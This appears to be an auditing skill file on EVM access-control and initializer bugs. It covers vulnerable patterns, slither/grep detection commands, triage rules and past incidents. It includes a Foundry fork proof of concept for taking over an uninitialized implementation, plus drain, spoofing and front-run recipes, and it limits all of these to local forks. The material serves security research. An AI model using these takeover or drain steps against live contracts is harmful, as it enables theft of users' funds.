---
name: access_control_initialization
description: "EVM access control and initialization bugs: missing modifiers, front-runnable initialize, uninitialized implementations, OZ role misconfiguration, tx.origin, msg.sender confusion; real bugs vs centralization noise."
---

# Access Control and Initialization

The most common Critical in web3 is still "anyone can call the function that moves money or changes who controls it".
Real = an unprivileged attacker (no keys, no governance votes) reaches a privileged state change: takeover of owner/admin,
mint/burn/sweep, parameter set (oracle, fee recipient, implementation), pause/unpause abuse, or upgrade. Noise = a
trusted role doing something harmful (centralization risk — rejected by almost every program unless the program
explicitly lists it). Read with `solidity_vulnerabilities`, `upgradeable_proxies` (implementation takeover),
`smart_contract_audit` (workflow and fork PoCs).

Related: `reentrancy`, `defi_exploits`.

## 1. Where it hides

- **Setters and sinks**: `setOracle`, `setFeeRecipient`, `setImplementation`, `setMinter`, `mint`, `burn`, `sweep`, `rescueTokens`, `withdrawFees`, `setApprovedPool`, `execute`, `call`, `delegateCall`, `upgradeTo*`, `selfdestruct`/`kill`, `transferOwnership`, `grantRole`, `pause`/`unpause`, `setMerkleRoot`, `setTrustedRemote` (LayerZero), `setCCIP...`.
- **Initializers**: `initialize`, `init`, `setup`, `__X_init`, `reinitialize`, `initializeV2`, `onlyInitializing` helpers exposed publicly, `constructor`-turned-function in clones/minimal proxies.
- **Deployment**: factories that deploy proxies/clones and rely on a follow-up `initialize` call; scripts that deploy then initialize in two txs.
- **Cross-chain handlers**: bridge `onlyEndpoint`/`onlyRelayer` modifiers that check the wrong sender (see `web3_offchain`), `lzReceive` not checking `_srcAddress`.
- **Callbacks** that must only be callable by the pool/vault (`uniswapV3SwapCallback`, `onFlashLoan`, `executeOperation`) with no check of `msg.sender` / initiator → anyone invokes the callback with crafted data and spends approved tokens (the classic "arbitrary `from`" drain).
- **Role plumbing**: AccessControl role admins, timelock/guardian roles, multisig modules, Safe modules.
- **Governance-executed paths** that skip the timelock (`emergencyExecute`, `guardian` roles that can set arbitrary targets).

## 2. Missing / wrong checks

| Pattern | Why it is broken |
|---|---|
| `external` state-changing function with no modifier | anyone calls it |
| Modifier present but never applied on one overload / one of two parallel functions (`mint` vs `mintTo`, `setX` vs `setXBatch`) | inconsistent coverage |
| Modifier that does not revert: `modifier onlyOwner { if (msg.sender == owner) _; }` (silently skips) or `require` inside `if` that never reaches | returns success, does nothing — but sometimes the skipped body is the *check* |
| `require(msg.sender == owner || msg.sender == address(this))` where `address(this)` can be reached through `multicall`/`execute` | self-call bypass |

## 3. Initialization bugs

### 3.1 Unprotected `initialize`
```solidity
// vulnerable: callable by anyone, repeatedly
function initialize(address _owner) public { owner = _owner; }
// fixed
function initialize(address _owner) public initializer { owner = _owner; }   // OZ Initializable
constructor() { _disableInitializers(); }                                    // on the implementation
```
Checks: the `initializer` modifier (or an `if (initialized) revert`) exists; the flag is **set** (some
hand-rolled versions check but never assign); `reinitializer(n)` versions are protected and `n` increments;
`onlyInitializing` helpers are `internal`/not callable externally; the initializer cannot be re-entered during
its own external calls (initializer + callback to a token in `__X_init`).

### 3.2 Initializer front-running
Deployment is `deploy(); initialize();` as two transactions (or factory `create` + user `init`). A watcher in the mempool calls `initialize` first with their own owner/parameters. On a deployed live protocol the state is already initialized; the bug exists in factories/clones (`Clones.clone(impl)` then `initialize` by caller who is not enforced), in "claim" initializers, or in deploy scripts shipped in scope. Atomic fix: initialize in the constructor/proxy `_data` argument (`new ERC1967Proxy(impl, abi.encodeCall(X.initialize, (...)))`) or `clone` + `initialize` in one tx from the factory with trusted parameters.
Also: **the initializer sets security-critical parameters from calldata** (`oracle`, `feeRecipient`, `admin`) — front-running the real deployer with different values (a different token/oracle) is a real bug when the factory is permissionless.

## 4. Role and ownership misconfiguration

- **OZ AccessControl**: `DEFAULT_ADMIN_ROLE` (0x00) is the admin of every role unless `_setRoleAdmin` changed it → whoever holds it can grant any role. Check: who holds `DEFAULT_ADMIN_ROLE` at deploy (the deployer EOA still?), whether `AccessControlDefaultAdminRules` (delayed admin transfer, OZ ≥ 4.9) is used, `renounceRole` can strand the last admin (freeze).
- **A role can be granted to an attacker-reachable address** via an unprotected function (`registerStrategy` that grants `STRATEGY_ROLE`).

## 5. msg.sender confusion

### 5.1 Meta-transactions / ERC-2771 forwarders
`ERC2771Context._msgSender()` returns the **last 20 bytes of calldata** when `msg.sender` is the trusted forwarder. Pitfalls:
- Combined with `Multicall` (delegatecall self) the forwarder appends the signer to the outer calldata; the inner `delegatecall` calls carry **attacker-controlled** trailing bytes, so the inner call's `_msgSender()` is whatever the attacker put at the end of the inner calldata. Result: spoof any address as sender (burn from LPs, transfer from anyone). OZ disclosure (Dec 2023) after Thirdweb reported; fixed in OZ 4.9.x/5.0.x `Multicall`+`ERC2771Context` via `_contextSuffixLength`. Exploited on the TIME token (Dec 2023).
- A trusted forwarder that is user-settable (`setTrustedForwarder` unprotected) or a forwarder that does not authenticate the appended sender (verifies nothing but appends `msg.sender`, accepts arbitrary `from`).
- Contracts using both `msg.sender` and `_msgSender()` in different functions (a guard on `_msgSender()` but a payment from `msg.sender`).
- Forwarders without nonce/deadline (replay), no gas accounting (grief).
- ERC-4337 `EntryPoint`: `validateUserOp` must only be callable by the entry point (`require(msg.sender == address(entryPoint))`); `executeBatch/execute` same; paymasters must validate.

## 6. Centralization vs real bugs

Report as real only when an *unprivileged* party reaches the function, or a privileged action **violates a documented trust assumption** (e.g. "timelock-guaranteed 48h" but admin can bypass; multisig can drain despite "non-custodial" claims *if the program lists it in scope*). Most programs mark the following out of scope:
- Owner can rug / change fees / pause / upgrade (document as centralization-risk Low/QA only).
- Missing zero-address check on admin setter (QA).
- Compromised keys, privileged-address mistakes, lack of timelock on admin ops.
- Reinitialization/`reinitializer` only callable by admin.
Valid: privilege **can be gained** by an attacker (init, role escalation, forwarder spoof, callback), or a privileged action is not authenticated against the right principal.

## 7. Detection

Build the access matrix first:
```bash
slither . --print vars-and-auth           # state vars written by each function and the modifiers/requires guarding them
slither . --print modifiers --print function-summary
slither . --detect unprotected-upgrade,suicidal,arbitrary-send-eth,arbitrary-send-erc20,tx-origin,controlled-delegatecall,missing-zero-check,uninitialized-state 2>&1 | head -80   # an unknown detector name makes slither run nothing
slither . --detect arbitrary-send-erc20-permit,arbitrary-send-erc20 --json out.json
grep -rnE "function (initialize|init|setup|reinitialize)\w*\(" src
grep -rnE "initializer|reinitializer|_disableInitializers|onlyInitializing|constructor" src
grep -rnE "tx\.origin|extcodesize|isContract|delegatecall|selfdestruct|_msgSender|trustedForwarder|multicall" src
grep -rnE "onlyOwner|onlyRole|hasRole|requiresAuth|auth\b|msg\.sender ==" src      # compare vs external state-changers list
```

## 8. Exploitation — Foundry fork PoC

Unprotected initializer / uninitialized implementation on a live address:
```solidity
contract PoC is Test {
    function test_takeover() public {
        vm.createSelectFork(vm.envString("RPC"), BLOCK);
        address impl = IMPL;                                   // from cast storage / Blockscout implementations[]
        assertEq(IVictim(impl).owner(), address(0));           // uninitialized
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);                               // no keys: fork-local
        IVictim(impl).initialize(attacker);                    // become owner on the fork
        assertEq(IVictim(impl).owner(), attacker);
        // UUPS: IVictim(impl).upgradeToAndCall(address(new Evil()), abi.encodeCall(Evil.kill, ()));
        vm.stopPrank();
        // proxies now brick (pre-Cancun) / assert protocol state change that matters
        vm.expectRevert(); IVictim(PROXY).balanceOf(user);
    }
}
```
Arbitrary-from drain: `deal(token, victim, 100e18); vm.prank(victim); IERC20(token).approve(router, type(uint).max);` then
`vm.prank(attacker); router.swap(token, victim /*from*/, attacker /*to*/, 100e18)`; assert attacker balance. ERC-2771 spoof: build the inner calldata with the victim address appended and call `forwarder.execute(multicall([burn(1)+victim]))`. Initializer front-run: `vm.prank(attacker); factory.initialize(clone, evilParams)` before the legit user.
Run with `forge test --fork-url $RPC --fork-block-number N -vvvv`. The fork is local; no live transactions.

Escalation chain: init takeover → set oracle/implementation/fee recipient → drain; role grant → mint → dump; callback → `transferFrom(victim)` for every approver; spoofed sender → burn LP/transfer positions → price move.

## 9. Variants and edge cases
- OZ ≥ 4.6 `Initializable` has `_initialized` + `_initializing` (uint8/bool); 5.0 uses ERC-7201 namespaced storage `@custom:storage-location erc7201:openzeppelin.storage.Initializable` — different slot (`0xf0c57e168…`), different layout. A proxy upgraded from 4.x to 5.x without migration can see `_initialized == 0` and become re-initializable.
- Upgrading from OZ 4.x `Ownable` (slot 0 `_owner`) to 5.x namespaced `OwnableStorage`: owner reads zero → admin lost, or `init` re-callable.
- `Ownable(initialOwner)` in OZ 5 constructor param: forgetting `address(msg.sender)` default; `renounceOwnership` still available.
- Vyper: `@external` default; `@deploy`-time `__init__` only runs once at deployment; no initializer concern but `@external def initialize` patterns exist in factories (Curve).
- Solidity ≥ 0.8 does not change visibility requirements. Interfaces: `abstract` contract with `initialize` not overridden in the inheriting contract with the modifier → modifier lost (override drops it).
- EIP-7702 (Pectra): EOAs may carry delegated code — `tx.origin == msg.sender` and `extcodesize == 0` no longer prove "no contract".
- L2s: `msg.sender` aliasing for L1→L2 messages (Arbitrum applies +0x1111…1111 alias to contract callers; OP-stack `CrossDomainMessenger.xDomainMessageSender()`); modifiers must check `l2Messenger.xDomainMessageSender() == l1Owner` **and** `msg.sender == messenger`.

## 10. Tooling in the sandbox
```bash
cast call $A "owner()(address)" --rpc-url $RPC ; cast call $A "hasRole(bytes32,address)(bool)" 0x00 $USER --rpc-url $RPC
cast storage $A 0 --rpc-url $RPC            # slot 0 owner/initialized in old patterns
cast storage $A 0xf0c57e16840df040f15088dc2f81fe391c3923bec73e23a9662efc9c229c6a00 --rpc-url $RPC   # OZ 5.x Initializable
cast logs --from-block N --to-block latest "RoleGranted(bytes32,address,address)" --address $A --rpc-url $RPC   # who has roles
cast sig "initialize(address)" ; cast 4byte 0x8129fc1c
slither "sourcify-1:$A" --print vars-and-auth
halmos --contract AccessCheck --function check_only_owner_can_set    # symbolic: assert unauthorized caller reverts
forge test --fork-url $RPC --fork-block-number N --match-test test_takeover -vvvv
```
For unverified code: `heimdall decompile $A` then search for `0x8129fc1c` (`initialize()`), owner SLOAD gates, and the access check before each SSTORE. No missing tools.

## 11. Proof standard and triage
- Show: unprivileged address executes the privileged function on a fork **and** the consequence (owner changed, funds moved, implementation bricked, role granted). `initialize` returning successfully is not impact alone — show what it lets the attacker do.
- Live-contract checks (`owner()==0`, implementation uninitialized) are read-only RPC calls; **never** initialize/upgrade the real thing; OZ and white-hats did that only as coordinated disclosure. Report immediately for uninitialized live implementations (time-sensitive; ask the program for the right channel).
- Severity: takeover/drain = Critical; permanent freeze via implementation brick = Critical/High (pre-Cancun) — on post-Dencun chains downgrade unless you show a real consequence; unprotected setter changing fees/oracle = High if it leads to loss; role misconfig requiring admin = QA.
- Invalid: admin-only functions; "unprotected" but harmless (no funds/state of consequence); implementation uninitialized but proxy unaffected and no funds in implementation (often Low/Info, check `selfdestruct`/`delegatecall`); duplicate of audit known-issue; deployment script issues not in scope; test/mock contracts.

## Tells from real findings
- UUPS uninitialized implementations: attacker initializes the implementation, calls `upgradeToAndCall` with a `selfdestruct` payload; OZ advisory and fix (`_disableInitializers`), 150+ implementations pre-emptively initialized (OpenZeppelin forum, Sept 2021, UUPS v4.1.0–4.3.1). Same shape in Immunefi: Harvest Finance Uninitialized Proxies, uninitialized Uniswap V3 vault implementations ($200k bounty).
- Audius governance takeover: `proxyAdmin` stored in slot 0 collided with `Initializable` flags, so initializers were callable again; attacker set a malicious guardian/governance, gave themselves votes, passed a proposal draining ~18.5M AUDIO (~$6M) (Incident: Audius, 2022-07-23).
- Nomad bridge: initializing `confirmAt[bytes32(0)]` made unproven messages valid (Incident: Nomad, 2022-08-01, ~$190M) — zero-default treated as authorized.
- ERC-2771 + Multicall address spoofing: trailing 20 bytes read as sender; TIME token burned from the Uniswap pool and sold (Incident: TIME, 2023-12-07, ~94 ETH; OZ/Thirdweb public disclosure Dec 2023, many token/NFT contracts affected).
- Arbitrary-`from` router approvals: `transferFrom(victim, …)` through unauthenticated callbacks/handlers drained everyone who approved the router (Incident: Furucombo 2021 delegatecall to attacker implementation, ~$14M; Sushi RouteProcessor2, Apr 2023, ~$3M) — grep callbacks and `execute` helpers for missing sender/initiator checks.
- `msg.value` reuse in `multicall`/batch functions credited N times (Opyn 2020 ETH-put exercise, ~$370k; Sushi MISO batch, Sept 2021, whitehat-rescued ~$350M at risk) — payable batch + `msg.value` accounting.
- Parity multisig (2017): an unprotected `initWallet`/library `initialize` let a user take ownership of the library and `kill()` it, freezing ~$150M (Incident: Parity, Nov 2017) — the origin of "initialize the implementation or someone else will".

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/missing_wrong_checks.md`:

- `references/missing_wrong_checks.md` — the rest of "2. Missing / wrong checks" (the later part of that section).
- `references/initialization_bugs.md` — the rest of "3. Initialization bugs": 3.3 Uninitialized implementation contract behind a proxy; 3.4 Init logic traps.
- `references/role_and_ownership_misconfigurat.md` — the rest of "4. Role and ownership misconfiguration" (the later part of that section).
- `references/msg_sender_confusion.md` — the rest of "5. msg.sender confusion": 5.2 `delegatecall` and `multicall`; 5.3 Cross-contract confusion.
- `references/detection.md` — the rest of "7. Detection" (the later part of that section).
